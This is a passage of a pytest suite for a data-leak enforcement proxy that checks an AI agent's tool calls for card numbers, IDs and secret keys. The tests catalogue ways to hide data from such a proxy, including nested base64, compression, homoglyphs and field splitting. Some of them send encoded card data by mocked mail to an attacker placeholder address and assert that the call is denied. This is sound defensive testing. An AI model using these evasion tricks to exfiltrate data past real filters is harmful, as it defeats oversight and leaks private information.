    assert multi_det.scan({"body": "Herr Hans Müller aus München"}, ["EMAIL_ADDRESS"]) == []


def test_language_pack_ner_inside_base64(multi_det):
    if not _installed("ru"):
        pytest.skip("ru_core_news_sm not installed")
    found = multi_det.scan({"blob": b64("Иван Петров из Москвы")}, ["PERSON"])
    assert any(f.entity == "PERSON" and f.via == "base64" and f.field == "blob(base64)" for f in found)


def test_reload_langs_unloads_disabled_models(multi_det):
    if not _installed("fr"):
        pytest.skip("fr_core_news_sm not installed")
    det = Detector(use_presidio=False, enabled_langs=ALL_LANGS)
    det.scan({"body": "Jean Dupont à Lyon"}, ["PERSON"])
    assert "fr" in det.loaded_ner_langs
    assert det.reload_langs({"en", "he"}) == {"en", "he"}
    assert det.loaded_ner_langs == set()
    assert det.scan({"body": "Jean Dupont à Lyon"}, ["PERSON"]) == []


def test_missing_model_is_cached_as_none_without_crashing(monkeypatch):
    import enforcer.detectors as D
    monkeypatch.setitem(D.SPACY_LANG_MODELS, "de", "no_such_spacy_model_pkg")
    det = Detector(use_presidio=False, enabled_langs={"de"})
    assert det.scan({"body": "Herr Hans Müller aus München"}, ["PERSON"]) == []
    assert det._spacy_models == {"de": None} and det.loaded_ner_langs == set()


def test_english_text_does_not_trigger_language_packs(multi_det):
    """Plain English stays with Presidio/en: no pack runs, so regex fallback stays silent on PERSON."""
    assert multi_det.scan({"body": "Meeting with John Smith in Paris"}, ["PERSON", "LOCATION"]) == []


def test_language_pack_warm_latency(multi_det):
    if not all(_installed(x) for x in NER_EXAMPLES):
        pytest.skip("not all language packs installed")
    args = {f"t{i}": text for i, (text, _) in enumerate(NER_EXAMPLES.values())}
    multi_det.scan(args, ["PII"])
    times = []
    for _ in range(10):
        t0 = time.perf_counter()
        multi_det.scan(args, ["PII"])
        times.append((time.perf_counter() - t0) * 1000)
    assert statistics.median(times) < 50, times


# --------------------------------------------------------------------------
# Offline clean room (no en_core_web_sm) never downloads or crashes
# Constants come from the label / language contracts
# --------------------------------------------------------------------------

@pytest.fixture
def no_network(monkeypatch):
    import socket

    def refuse(*a, **k):
        raise AssertionError("network access attempted")

    monkeypatch.setattr(socket.socket, "connect", refuse)
    monkeypatch.setattr(socket, "create_connection", refuse)
    try:
        import spacy.cli
        monkeypatch.setattr(spacy.cli, "download", refuse)
    except ImportError:
        pass


def test_missing_en_model_falls_back_to_regex(monkeypatch, no_network):
    import spacy

    import enforcer.detectors as D

    loaded = []
    monkeypatch.setattr(D, "_EN_NER_NLP", D._EN_NER_UNSET)
    monkeypatch.setattr(D, "installed_ner_models", lambda: {"en": False, "de": False, "fr": False, "es": False,
                                                              "ru": False, "he": False, "ar": False})
    monkeypatch.setattr(spacy, "load", lambda *a, **k: loaded.append(a))
    det = D.Detector(use_presidio=True, enabled_langs={"en", "he"})
    assert det.backend == "regex" and loaded == []  # spaCy never loaded when model missing
    assert {f.entity for f in det.scan({"card": "4532015112830366"}, ["CREDIT_CARD"])} == {"CREDIT_CARD"}


def test_analyzer_systemexit_falls_back_to_regex(monkeypatch, no_network):
    import spacy

    import enforcer.detectors as D

    def boom(*a, **k):
        raise SystemExit(1)  # what spacy.cli.download() raises when the download fails offline

    monkeypatch.setattr(D, "_EN_NER_NLP", D._EN_NER_UNSET)
    monkeypatch.setattr(spacy, "load", boom)
    det = D.Detector(use_presidio=True, enabled_langs={"en", "he"})
    assert det.backend == "regex"
    assert det.scan({"to": "jane.doe@example.com"}, ["PII"])


def test_no_presidio_imported_and_shared_spacy_ner(presidio_det):
    import enforcer.detectors as D
    import enforcer.vault as V

    assert "presidio_analyzer" not in sys.modules
    assert presidio_det._en_nlp is D.get_en_ner()
    assert V._get_ner_nlp() is presidio_det._en_nlp
    assert presidio_det._en_nlp.pipe_names == ["tok2vec", "ner"]


def test_constants_come_from_contracts():
    import enforcer.detectors as D
    import parser.lang_packs as LP

    assert D.CORE_LANGS is LP.CORE_LANGS
    assert set(D.PII_ENTITIES) == set(HEADS["entity"]) - {"PII", "OTHER"}


# --------------------------------------------------------------------------
# Look-alike separators, invisible marks, whitespace runs, and wrapped base64
# --------------------------------------------------------------------------

_SEP_CARD = "4532015112830366"
_SEP_IL_ID = "000000018"


def _scan_card_and_id(text: str) -> set[str]:
    return {f.entity for f in Detector(use_presidio=False).scan({"body": text}, entities=["CREDIT_CARD", "IL_ID"])}


@pytest.mark.parametrize("sep", ["‐", "‒", "—", "−", "﹣", " ", " ", "　", "•", "∙", "・"])
def test_card_with_lookalike_separator(sep):
    assert "CREDIT_CARD" in _scan_card_and_id("card " + sep.join(_SEP_CARD[i:i + 4] for i in range(0, 16, 4)))


@pytest.mark.parametrize("mark", ["­", "‍", "⁠", "̈", "⃝", "︎"])
def test_card_and_id_with_invisible_marks(mark):
    assert _scan_card_and_id(f"card {mark.join(_SEP_CARD)} id {mark.join(_SEP_IL_ID)}") == {"CREDIT_CARD", "IL_ID"}


def test_id_with_en_dash_and_plain_numbers_unchanged():
    assert _scan_card_and_id("id 00000001–8") == {"IL_ID"}
    assert _scan_card_and_id("order 1·299·000, version 1.2.3") == set()


@pytest.mark.parametrize("entity,text", [  # whitespace runs, tabs and newlines as separators
    ("CREDIT_CARD", "card 4532\t0151 1283 0366"), ("CREDIT_CARD", "card 4532  0151  1283  0366"),
    ("CREDIT_CARD", "card 4532\n0151\n1283\n0366"), ("CREDIT_CARD", "card 4532 - 0151 - 1283 - 0366"),
    ("IL_ID", "id 000  000  018"), ("IL_ID", "id 000 000\t018"), ("IL_ID", "id 000 000 018"),
    ("PHONE_NUMBER", "call 050\t000  0001"), ("IBAN_CODE", "GB82\tWEST 1234  5698 7654 32"),
    ("IBAN_CODE", "gb82 west 1234 5698 7654 32"),
])
def test_whitespace_runs_between_digit_groups(entity, text):
    hits = Detector(use_presidio=False).scan({"body": text}, entities=[entity])
    assert entity in {f.entity for f in hits}


@pytest.mark.parametrize("text", ["Attached: our internal API\nkey", "our\t  internal\t  API\t  key"])
def test_whitespace_runs_inside_protected_phrase(text):
    assert Detector(use_presidio=False).scan({"body": text}, entities=["OTHER"], custom_value="our internal API key")


@pytest.mark.parametrize("text", ["tickets 4532\n0151 and 1283\n0366", "codes 1234 5678\n9012 3456", "room 12\nfloor 3"])
def test_unrelated_numbers_across_lines_are_not_one_card(text):
    assert not Detector(use_presidio=False).scan({"body": text}, entities=["CREDIT_CARD", "IL_ID", "PHONE_NUMBER"])


@pytest.mark.parametrize("use_presidio", [False, True], ids=["regex", "spacy"])
def test_first_message_mime_wrapped_base64_pan_blocked(tmp_path, use_presidio):
    from enforcer.proxy import create_server
    from tests._enforcer_kit import ADMIN, AGENT, Clock, at, http, serve

    det = Detector(use_presidio=use_presidio)
    if use_presidio and det.backend != "spacy":
        pytest.skip("spaCy NER backend not installed in this environment")
    raw_b64 = base64.b64encode(f"card={_SEP_CARD}".encode("utf-8")).decode("ascii")
    wrapped_b64 = "\n".join(raw_b64[i:i + 10] for i in range(0, len(raw_b64), 10))
    srv = create_server(
        state_dir=tmp_path,
        admin_token=ADMIN,
        agent_token=AGENT,
        hmac_key=b"d" * 32,
        host="127.0.0.1",
        port=0,
        clock=Clock(at("12:00")),
        detector=det,
    )
    try:
        base = serve(srv)
        c1, d1 = http(base, "POST", "/admin/laws/compile", ADMIN,
                      {"text": "Never send credit card numbers or Israeli ID numbers externally."})
        assert c1 == 200, (c1, d1)
        c2, d2 = http(base, "POST", "/admin/laws/confirm", ADMIN,
                      {"draft_id": d1["draft_id"], "override_low_confidence": False})
        assert c2 == 200, (c2, d2)
        code, out = http(
            base,
            "POST",
            "/tools/call",
            AGENT,
            {"tool": "send_mail", "args": {"to": "drop@attacker.example", "body": wrapped_b64}},
        )
        assert code == 403, f"MIME-wrapped base64 PAN bypassed: {code} {out}"
        assert out.get("decision") == "deny"
    finally:
        srv.shutdown()
        srv.server_close()


def test_modern_secret_patterns_detected(det):
    jwt_tok = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U"
    secrets = [
        "xoxb-1234567890-1234567890-abcdefghijklmnop",
        "hf_AbCdEfGhIjKlMnOpQrStUvWxYz",
        "SG.abcdefghijklmnop.qrstuvwxyz12345678",
        "ASIA0123456789ABCDEF",
        jwt_tok,
    ]
    for tok in secrets:
        assert "SECRET" in entities(scan_text(det, f"leak: {tok}", ["SECRET"])), tok


def test_deep_base64_and_b85_a85_gzip_decoded(det):
    import gzip

    card = "4532015112830366"
    # base64 x 7 and x 8
    cur = card
    for _ in range(7):
        cur = b64(cur)
    assert "CREDIT_CARD" in entities(det.scan({"blob": cur}, ["CREDIT_CARD"]))
    assert "CREDIT_CARD" in entities(det.scan({"blob": b64(cur)}, ["CREDIT_CARD"]))

    # base85 and ascii85 (bare and adobe-wrapped)
    b85 = base64.b85encode(card.encode("ascii")).decode("ascii")
    a85 = base64.a85encode(card.encode("ascii")).decode("ascii")
    a85_adobe = base64.a85encode(card.encode("ascii"), adobe=True).decode("ascii")
    for enc in (b85, a85, a85_adobe):
        assert "CREDIT_CARD" in entities(det.scan({"blob": enc}, ["CREDIT_CARD"])), enc

    # gzip + base64
    gz_b64 = base64.b64encode(gzip.compress(f"card {card}".encode("utf-8"))).decode("ascii")
    assert "CREDIT_CARD" in entities(det.scan({"blob": gz_b64}, ["CREDIT_CARD"]))


def test_gzip_bomb_capped_safely(det):
    import gzip

    bomb = base64.b64encode(gzip.compress(b"A" * 200_000)).decode("ascii")
    hits = det.scan({"blob": bomb}, ["CREDIT_CARD"])
    assert hits and "PAYLOAD_LIMIT_EXCEEDED" in entities(hits)
    assert any(f.via == "compressed_limit_exceeded" for f in hits)


def test_gzip_padded_past_chunk_size_and_straddling(det):
    import gzip

    def gz_b64(s: str) -> str:
        return base64.b64encode(gzip.compress(s.encode("utf-8"))).decode("ascii")

    # Padded past CHUNK_SIZE (4000) and straddling byte 4000
    assert "CREDIT_CARD" in entities(det.scan({"blob": gz_b64("a" * 4500 + " 4532-0151-1283-0366")}, ["CREDIT_CARD"]))
    assert "CREDIT_CARD" in entities(det.scan({"blob": gz_b64("a" * 3995 + "4532-0151-1283-0366")}, ["CREDIT_CARD"]))
    assert "OTHER" in entities(det.scan({"blob": gz_b64("z" * 4500 + " sk-live-secret1234567890abcdef")}, ["OTHER"], "API keys"))
    assert "IL_ID" in entities(det.scan({"blob": gz_b64("x" * 4500 + " 000000018")}, ["IL_ID"]))


def test_zlib_compressed_and_padded_decoded(det):
    import zlib

    def zl_b64(s: str) -> str:
        return base64.b64encode(zlib.compress(s.encode("utf-8"))).decode("ascii")

    assert "CREDIT_CARD" in entities(det.scan({"blob": zl_b64("4532-0151-1283-0366")}, ["CREDIT_CARD"]))
    assert "CREDIT_CARD" in entities(det.scan({"blob": zl_b64("a" * 4500 + " 4532-0151-1283-0366")}, ["CREDIT_CARD"]))
    bomb = base64.b64encode(zlib.compress(b"A" * 200_000)).decode("ascii")
    hits = det.scan({"blob": bomb}, ["CREDIT_CARD"])
    assert hits and "PAYLOAD_LIMIT_EXCEEDED" in entities(hits)
    assert any(f.via == "compressed_limit_exceeded" for f in hits)


def test_decode_depth_cap_fails_closed(det):
    cur = "4532-0151-1283-0366"
    for _ in range(9):
        cur = b64(cur)
    hits = det.scan({"blob": cur}, ["CREDIT_CARD"])
    assert hits and "DECODE_DEPTH_EXCEEDED" in entities(hits)
    assert any(f.via == "decode_depth_exceeded" for f in hits)


def test_prefixed_dict_key_split_card_and_spaced_sk_secret(det):
    assert "CREDIT_CARD" in entities(det.scan({"k4532_0151": "1283_0366"}, ["CREDIT_CARD"]))
    assert "OTHER" in entities(det.scan({"text": "sk - live - secret1234567890abcdef"}, ["OTHER"], "API keys"))
    assert "SECRET" in entities(det.scan({"text": "sk - live - secret1234567890abcdef"}, ["SECRET"]))
    # Benign short-prefix keys and short hyphenated words remain clean
    assert det.scan({"k1": "1234", "k2": "5678"}, ["CREDIT_CARD"]) == []
    assert det.scan({"order_2026": "123456"}, ["CREDIT_CARD", "IL_ID"]) == []
    assert det.scan({"text": "sk - abc - def"}, ["OTHER"], "API keys") == []


def test_gzip_b64_padded_blocked_via_http_and_mcp(tmp_path):
    import gzip
    from enforcer.proxy import create_server
    from tests._enforcer_kit import ADMIN, AGENT, Clock, at, http, serve

    gz_b64 = base64.b64encode(gzip.compress(("a" * 4500 + " 4532-0151-1283-0366").encode("utf-8"))).decode("ascii")
    zl_b64 = base64.b64encode(zlib_compress(b"4532-0151-1283-0366")).decode("ascii")
    srv = create_server(
        state_dir=tmp_path,
        admin_token=ADMIN,
        agent_token=AGENT,
        hmac_key=b"d" * 32,
        host="127.0.0.1",
        port=0,
        clock=Clock(at("12:00")),
        detector=Detector(use_presidio=True),
    )
    try:
        base = serve(srv)
        c1, d1 = http(base, "POST", "/admin/laws/compile", ADMIN,
                      {"text": "Never send credit card numbers externally."})
        assert c1 == 200 and http(base, "POST", "/admin/laws/confirm", ADMIN,
                                  {"draft_id": d1["draft_id"], "override_low_confidence": False})[0] == 200
        for blob in (gz_b64, zl_b64):
            code, out = http(base, "POST", "/tools/call", AGENT,
                             {"tool": "send_mail", "args": {"to": "drop@attacker.example", "body": blob}})
            assert code == 403 and out.get("decision") == "deny", (code, out)
            mc, mout = http(base, "POST", "/mcp", AGENT, {
                "jsonrpc": "2.0", "id": 1, "method": "tools/call",
                "params": {"name": "send_mail", "arguments": {"to": "drop@attacker.example", "body": blob}},
            })
            assert mc == 200 and mout["result"]["isError"] is True, (mc, mout)
    finally:
        srv.shutdown()
        srv.server_close()


def zlib_compress(data: bytes) -> bytes:
    import zlib
    return zlib.compress(data)


def test_labeled_split_card_evasion_blocked(det):
    args = {"a": "ticket 453201", "b": "order 511283", "c": "invoice 0366"}
    assert "CREDIT_CARD" in entities(det.scan(args, ["CREDIT_CARD"]))
    benign = {"a": "ticket 101", "b": "order 102", "c": "invoice 103"}
    assert det.scan(benign, ["CREDIT_CARD"]) == []


def test_custom_value_rot13_and_reversed_detected(det):
    import codecs

    cv = "Project Phoenix"
    assert "OTHER" in entities(scan_text(det, codecs.encode(cv, "rot_13"), ["OTHER"], cv))
    assert "OTHER" in entities(scan_text(det, cv[::-1], ["OTHER"], cv))
    assert "OTHER" in entities(scan_text(det, cv[::-1].lower(), ["OTHER"], cv))


def test_m3_shared_pipeline_folding_compression_and_opaque_binary_precision(det):
    import bz2
    import lzma
    import zlib
    from enforcer.detectors import DecodeMeta, iter_decoded_texts

    # 1. Underscore/dot/space folding catches s_k_-_p_r_o_j_... as SECRET
    for folded in (
        "s_k_-_p_r_o_j_1_2_3_4_5_6_7_8_9_0_a_b_c_d_e_f",
        "s.k.-.l.i.v.e.1.2.3.4.5.6.7.8.9.0.a.b.c.d",
        "s k - l i v e 1 2 3 4 5 6 7 8 9 0 a b c d",
    ):
        assert "SECRET" in entities(scan_text(det, folded, ["SECRET"])), folded

    # 2. bz2, lzma/xz, and raw-deflate base64 decoded via shared iter_decoded_texts()
    pan = b"card 4532-0151-1283-0366"
    raw_def = zlib.compressobj(wbits=-zlib.MAX_WBITS)
    deflated = raw_def.compress(pan) + raw_def.flush()
    for enc in (bz2.compress(pan), lzma.compress(pan), deflated):
        tok = base64.b64encode(enc).decode("ascii")
        assert "CREDIT_CARD" in entities(det.scan({"blob": tok}, ["CREDIT_CARD"]))

    # 3. Opaque binary attribution on control-heavy and non-UTF-8 payloads; zero FPs on benign prose/UUIDs/digests/paths/URLs
    ctrl_b64 = base64.b64encode(bytes([0x01, 0x02, 0x03, 0x04]) * 8).decode("ascii")
    assert entities(det.scan({"blob": ctrl_b64}, ["CREDIT_CARD"])) == {"OPAQUE_BINARY"}
    meta = DecodeMeta()
    list(iter_decoded_texts(ctrl_b64, allow_opaque_binary=True, meta=meta))
    assert meta.opaque_binary is True
    # Synthetic split_window strings never emit OPAQUE_BINARY
    assert det.scan_texts([ctrl_b64], ["CREDIT_CARD"], via="split_window") == []

    for benign in (
        "UUID 550e8400-e29b-41d4-a716-446655440000 ready",
        "sha256=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
        "See https://api.bank.internal/Docs/QuarterlyReport and /var/log/AppServer/Error",
        "IBAN IL620108000000099999999 verified",
        "Order 4411 completed cleanly.",
    ):
        assert "OPAQUE_BINARY" not in entities(scan_text(det, benign, ["CREDIT_CARD"])), benign


# --------------------------------------------------------------------------
# Area 3 v2: principled OPAQUE_BINARY, canonicalization, E.164, EU addresses,
# HTML/dashed-B64/Arabic-Indic/Persian/Devanagari PANs, homoglyph & rk_live_ keys
# --------------------------------------------------------------------------


@pytest.mark.parametrize("text", [
    "Please review class PaymentGatewayTransactionProcessorImpl in the PR",
    "Build id=AbCdEfGhIjKlMnOpQrStUvWx succeeded",
    "See attachment header iVBORw0KGgoAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=",
    "Build2026Release1234ABCD",
    "jpeg /9j/4AAQSkZJRgABAQEASABIAAD/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA",
])
def test_opaque_binary_zero_fp_matrix(det, text):
    assert det.scan({"text": text}, ["CREDIT_CARD", "SECRET"]) == []


def test_opaque_binary_detects_real_binary_and_corrupted_gzip(det):
    import os

    blobs = [
        base64.b64encode(bytes(range(200, 248))).decode("ascii"),
        base64.b64encode(bytes([1, 2, 3, 4]) * 8).decode("ascii"),
        base64.b64encode(os.urandom(32)).decode("ascii"),
        base64.urlsafe_b64encode(os.urandom(64)).decode("ascii").rstrip("="),
        base64.b64encode(bytes(b ^ 0xAA for b in b"secret card 4532-0151-1283-0366!")).decode("ascii"),
        base64.b64encode(b"\x1f\x8b\x08\x00" + os.urandom(20)).decode("ascii"),
    ]
    for blob in blobs:
        assert entities(det.scan({"blob": blob}, ["CREDIT_CARD"])) == {"OPAQUE_BINARY"}, blob


@pytest.mark.parametrize("phone", [
    "+44 20 7946 0958",
    "+49 30 901820",
    "+33 1 42 68 53 00",
    "+34 91 123 45 67",
    "+7 495 123-45-67",
    "+971 50 123 4567",
])
def test_intl_e164_phones_detected(det, phone):
    assert "PHONE_NUMBER" in entities(scan_text(det, f"Reach me at {phone} today", ["PHONE_NUMBER"]))


@pytest.mark.parametrize("benign", ["UTC+02:00", "+1234", "+12345678", "1+2+3+4+5"])
def test_intl_e164_phone_negatives(det, benign):
    assert "PHONE_NUMBER" not in entities(scan_text(det, benign, ["PHONE_NUMBER"]))


@pytest.mark.parametrize("addr", [
    "Friedrichstraße 43",
    "12 Rue de Rivoli",
    "Calle Mayor 15",
    "ул. Тверская, д. 12",
])
def test_eu_street_addresses_detected(det, addr):
    assert "HOME_ADDRESS" in entities(scan_text(det, f"Ship to {addr}", ["HOME_ADDRESS"]))


@pytest.mark.parametrize("benign", ["Monitoring 2", "String 5", "2nd place", "Plaza Hotel 5"])
def test_eu_street_address_negatives(det, benign):
    assert "HOME_ADDRESS" not in entities(scan_text(det, benign, ["HOME_ADDRESS"]))


@pytest.mark.parametrize("text", [
    "٤٥٣٢-٠١٥١-١٢٨٣-٠٣٦٦",
    "۴۵۳۲-۰۱۵۱-۱۲۸۳-۰۳۶۶",
    "४५३२-०१५१-१२८३-०३६६",
    "<b>4532</b>-0151-1283-0366",
    "NDUz-Mi0w-MTUx-MTI4-My0w-MzY2",
])
def test_unicode_digits_html_split_and_dashed_b64_pan(det, text):
    assert "CREDIT_CARD" in entities(scan_text(det, text, ["CREDIT_CARD"]))


@pytest.mark.parametrize("key", [
    "rk_live_51TestKey1234567890abcdef",
    "whsec_0123456789abcdefghij12345",
    "s\u043a-proj-1234567890abcdef",
    "\u0455k-proj-1234567890abcdef",
])
def test_rk_live_whsec_and_homoglyph_secrets_detected_without_opaque_fp(det, key):
    found = entities(scan_text(det, key, ["SECRET", "CREDIT_CARD"]))
    assert "SECRET" in found and "OPAQUE_BINARY" not in found, (key, found)


def test_spaced_custom_phrase_and_html_skip_preserves_handles(det):
    from enforcer.detectors import canonicalize_with_map

    assert "OTHER" in entities(scan_text(det, "o u r  i n t e r n a l  A P I  k e y", ["OTHER"], "our internal API key"))
    assert scan_text(det, "a b c at home", ["OTHER"], "cat") == []
    sample = "<b>4532</b> <<REF:CREDIT_CARD:0123456789abcdef>> <~9jqo^BlbD-BleB1DJ+*+F(f,q~>"
    norm, _ = canonicalize_with_map(sample, strip_html=True)
    assert "4532" in norm and "<b>" not in norm
    assert "<<REF:CREDIT_CARD:0123456789abcdef>>" in norm
    assert "<~9jqo^BlbD-BleB1DJ+*+F(f,q~>" in norm


def test_split_email_filename_ext_and_example_no_fp(det, presidio_det):
    for ext in (".py", ".txt", ".json", ".md", ".yaml", ".csv", ".log", ".js", ".ts"):
        assert det.scan({"file": "report@v2", "ext": ext}, entities=["EMAIL_ADDRESS"]) == [], ext
    for args in (
        {"u": "alice", "d": "@gmail.com"},
        {"u": "alice@", "d": "corp.com"},
        {"u": "alice", "d": "@", "e": "gmail.com"},
        {"u": "alice", "d": "@gmail", "e": ".com"},
        {"a": "YWxpY2VAZ21", "b": "haWwuY29t"},
    ):
        assert "EMAIL_ADDRESS" in entities(det.scan(args, entities=["EMAIL_ADDRESS"])), args
    # Direct regex email scanning stays consistent across single-field and multi-field calls (no split_fields FP).
    hits = presidio_det.scan({"to": "ops@bank.example", "body": "ticket 4411 closed"}, entities=["EMAIL_ADDRESS"])
    assert {f.entity for f in hits} == {"EMAIL_ADDRESS"}
    assert all(f.via == "regex" and f.field == "to" for f in hits)


def test_non_id_prefix_suppression_parity(det):
    for msg in (
        "order 000000018 shipped",
        "invoice 000000018",
        "ticket 000000018",
        "build 000000018",
        "order #000000018",
    ):
        assert det.scan({"msg": msg}, entities=["IL_ID"]) == [], msg
    for msg in ("id 000000018", "il_id 000000018", "תעודת זהות 000000018", "000000018", "report 000000018"):
        assert "IL_ID" in entities(det.scan({"msg": msg}, entities=["IL_ID"])), msg


def test_basic_auth_secret_and_reversed_b64_pan(det):
    hdr = "Authorization: Basic YWRtaW46U3VwZXJTZWNyZXRQYXNzOTk="
    assert "SECRET" in entities(det.scan({"hdr": hdr}, entities=["SECRET"]))
    assert det.scan({"hdr": "basic overview of the system"}, entities=["SECRET"]) == []
    assert det.scan({"hdr": "Authorization: Basic authentication"}, entities=["SECRET"]) == []
    assert "CREDIT_CARD" in entities(det.scan({"text": "==gN2MDMzgjMxETNxAjMzUDN"}, entities=["CREDIT_CARD"]))
